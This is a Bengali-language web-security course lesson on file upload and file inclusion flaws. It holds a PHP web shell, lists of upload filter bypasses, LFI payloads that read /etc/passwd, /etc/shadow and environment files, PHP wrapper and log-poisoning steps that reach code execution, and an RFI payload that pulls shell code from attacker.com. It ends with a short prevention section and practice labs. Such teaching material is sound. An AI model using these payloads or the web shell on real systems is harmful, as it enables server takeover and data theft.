# ক্লাস ২১: File Upload ও Inclusion Vulnerabilities 📁

## 📌 এই ক্লাসে যা শিখবেন

- Unrestricted File Upload
- Local File Inclusion (LFI)
- Remote File Inclusion (RFI)
- Path Traversal / Directory Traversal
- ফিল্টার বাইপাস ও Shell Upload

---

## ১. Unrestricted File Upload

### কী ঘটে?

```
ওয়েব অ্যাপে ফাইল আপলোড ফিচারে যখন সঠিক validation নেই,
তখন attacker ম্যালিশাস ফাইল (web shell) আপলোড করতে পারে।
```

### PHP Web Shell

```php
<?php system($_GET['cmd']); ?>
# সেভ করুন: shell.php
# আপলোড করুন
# অ্যাক্সেস: http://target.com/uploads/shell.php?cmd=whoami
```

### ফিল্টার বাইপাস

```
Extension bypass:
├── shell.php.jpg
├── shell.php%00.jpg (Null byte — পুরনো PHP)
├── shell.pHp (Case variation)
├── shell.php5, shell.phtml, shell.phar
├── shell.php.
├── shell.php;.jpg
└── shell.php%0a.jpg

Content-Type bypass:
├── Content-Type: image/jpeg (PHP ফাইলের জন্য)
└── Magic bytes: GIF89a<?php system($_GET['cmd']); ?>

.htaccess upload:
AddType application/x-httpd-php .jpg
→ এরপর .jpg ফাইলে PHP code রাখলে execute হবে!
```

---

## ২. Local File Inclusion (LFI)

### কী ঘটে?

```
সার্ভার-সাইড কোডে ফাইল include করার সময় ইউজার ইনপুট ব্যবহার হলে,
attacker সার্ভারের যেকোনো ফাইল পড়ে নিতে পারে।

Vulnerable code: include($_GET['page']);
URL: http://target.com/?page=../../../etc/passwd
```

### LFI Payloads

```
# Linux
?page=../../../etc/passwd
?page=../../../etc/shadow
?page=../../../etc/hosts
?page=../../../proc/self/environ
?page=../../../var/log/apache2/access.log

# Windows
?page=..\..\..\..\windows\system32\drivers\etc\hosts
?page=..\..\..\..\windows\win.ini

# PHP Wrappers (⭐ অত্যন্ত গুরুত্বপূর্ণ!)
?page=php://filter/convert.base64-encode/resource=index.php  → সোর্স কোড পড়ুন
?page=php://input  → POST body এ PHP কোড execute
?page=data://text/plain,<?php system('id'); ?>
?page=expect://whoami

# Log Poisoning → LFI to RCE
# Step 1: User-Agent এ PHP কোড পাঠান
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/
# Step 2: Log ফাইল include করুন
?page=../../../var/log/apache2/access.log&cmd=whoami
```

---

## ৩. Remote File Inclusion (RFI)

```
RFI = বাইরের সার্ভার থেকে ফাইল include করা

Condition: allow_url_include = On (PHP)

Payload:
?page=http://attacker.com/shell.txt

shell.txt content:
<?php system($_GET['cmd']); ?>

URL: ?page=http://attacker.com/shell.txt&cmd=whoami
```

---

## ৪. Path Traversal / Directory Traversal

```
ওয়েব রুটের বাইরে ফাইল অ্যাক্সেস করা।

Payloads:
../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd    (URL encoding)
..%252f..%252f..%252fetc%252fpasswd  (Double encoding)
....//....//....//etc/passwd    (Filter bypass)
..;/..;/..;/etc/passwd         (Tomcat)

Tools:
dotdotpwn -m http -h target.com
```

---

## ৫. প্রতিরোধ

```
File Upload:
├── Extension whitelist (শুধু .jpg, .png, .gif)
├── Content-Type ও Magic bytes validate
├── ফাইল rename করুন (random name)
├── আপলোড ডিরেক্টরিতে execution বন্ধ
├── আলাদা ডোমেইনে ফাইল serve করুন
└── File size limit

LFI/RFI:
├── ইউজার ইনপুট দিয়ে file include না করা
├── Whitelist approach (শুধু অনুমোদিত ফাইল)
├── allow_url_include = Off
├── open_basedir restriction
└── chroot environment
```

---

## ৬. ল্যাব

```
১. DVWA → File Upload, File Inclusion
২. PortSwigger → File upload, Path traversal labs
৩. Upload Labs (GitHub) → Upload bypass challenges
```

---

## ✅ চেকলিস্ট

- [ ] File upload bypass techniques জানি
- [ ] PHP web shell তৈরি করতে পারি
- [ ] LFI ও RFI পার্থক্য বুঝি
- [ ] PHP wrappers ব্যবহার জানি
- [ ] Log poisoning বুঝি
- [ ] Path traversal payloads জানি

---

[⬅️ আগের ক্লাস](class-20.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ২২ — API সিকিউরিটি](class-22.md)
